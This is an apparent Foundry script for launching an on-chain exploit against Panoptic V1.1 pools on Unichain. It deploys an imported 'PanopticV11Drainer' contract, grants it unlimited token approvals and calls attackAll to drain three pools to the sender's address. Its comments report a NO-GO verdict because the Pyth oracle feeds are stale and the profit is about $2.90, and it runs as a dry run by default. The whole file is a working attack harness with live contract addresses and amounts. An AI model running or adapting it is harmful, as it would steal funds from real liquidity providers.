// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "../src/PanopticV11Drainer.sol";

interface VmScript254 {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IPythS254 {
    function getPriceNoOlderThan(bytes32, uint256) external view returns (int64, uint64, int32, uint256);
}

/// @notice EX-254 Panoptic V1.1 Unichain guarded script. Verdict NO-GO:
///  - live Pyth ETH/BTC feeds are stale (revert StalePrice at fresh pin 67844641); Hermes crypto-spot
///    entitlement is unavailable, and replaying a 1-second-old Pyth Core VAA from Arbitrum fails
///    Wormhole verification (InvalidWormholeVaa) on Unichain's old guardian set 7 core; gate not manufacturable;
///  - even if the oracle were fresh, all-in net after gas, DEX swaps and Relay bridge is ~$2.90 < $5.
/// Dry-run by default; broadcast requires CONFIRM_BROADCAST=YES_EX254_NO_GO + PRIVATE_KEY and fresh Pyth reads
/// (which currently always revert, so broadcast aborts before any tx).
contract PanopticV11Guard {
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;
    address constant PYTH = 0x2880aB155794e7179c9eE2e38200202908C17B43;
    bytes32 constant FEED_ETH = 0xff61491a931112ddf1bd8147cd1b641375f79f5825126d665480874634fd0ace;
    bytes32 constant FEED_BTC = 0xe62df6c8b4a85fe1a67db44dc12de5db330f7ac66b72dc658afedf0f4a415b43;
    address constant USDT0 = 0x9151434b16b9763660705744891fA906F660EcC5;
    address constant USDC = 0x078D782b760474a361dDA0AF3839290b0EF57AD6;
    address constant WBTC = 0x927B51f251480a681271180DA4de28D44EC4AfB8;
    uint256 constant X0_ED = 4026052185961228;
    uint256 constant PULL_USDT0 = 99008;
    uint256 constant PULL_USDC = 88472;
    uint256 constant PULL_WBTC = 13012;
    address constant POOL_ED = 0x0000eD265C5EDAa58C3eAF503F8bFE2ccaB1C0aD;
    bytes32 constant CONFIRM_HASH = keccak256("YES_EX254_NO_GO");

    VmScript254 constant vm = VmScript254(address(uint160(uint256(keccak256("hevm cheat code")))));

    function _log(string memory s) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function _pythFresh() internal view returns (bool) {
        try IPythS254(PYTH).getPriceNoOlderThan(FEED_ETH, 7200) returns (int64, uint64, int32, uint256) {
            try IPythS254(PYTH).getPriceNoOlderThan(FEED_BTC, 7200) returns (int64, uint64, int32, uint256) {
                return true;
            } catch { return false; }
        } catch { return false; }
    }

    function run() external {
        require(block.chainid == 130, "ABORT: wrong chain id (want Unichain 130)");
        require(POOL_ED.code.length == 310, "ABORT: pool clone code size changed");
        require(USDT0.code.length > 0 && USDC.code.length > 0 && WBTC.code.length > 0, "ABORT: token code missing");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        bool fresh = _pythFresh();

        if (!armed) {
            _log("DRY_RUN preflight OK: Unichain 130, Panoptic V1.1 pool clone code present.");
            _log(fresh ? "Pyth fresh" : "Pyth feeds STALE/UNREACHABLE (getPriceNoOlderThan reverts StalePrice)");
            _log("VERDICT NO-GO: oracle gate not manufacturable (InvalidWormholeVaa on replay) and all-in net ~$2.90 < $5.");
            _log("Broadcast requires CONFIRM_BROADCAST=YES_EX254_NO_GO and PRIVATE_KEY env; no tx sent.");
            return;
        }
        require(fresh, "ABORT: Pyth ETH/BTC feeds stale (StalePrice); gateway gate not satisfiable");

        address sender = vm.addr(pk);
        require(IERC20D(USDT0).balanceOf(sender) >= PULL_USDT0, "ABORT: sender USDT0 below required");
        require(IERC20D(USDC).balanceOf(sender) >= PULL_USDC, "ABORT: sender USDC below required");
        require(IERC20D(WBTC).balanceOf(sender) >= PULL_WBTC, "ABORT: sender WBTC below required");

        vm.startBroadcast(pk);
        PanopticV11Drainer drainer = new PanopticV11Drainer();
        IERC20D(USDT0).approve(address(drainer), type(uint256).max);
        IERC20D(USDC).approve(address(drainer), type(uint256).max);
        IERC20D(WBTC).approve(address(drainer), type(uint256).max);
        drainer.attackAll{value: X0_ED}(payable(sender));
        vm.stopBroadcast();
        _log("Broadcast complete: all 3 pools drained; proceeds returned to sender.");
    }
}
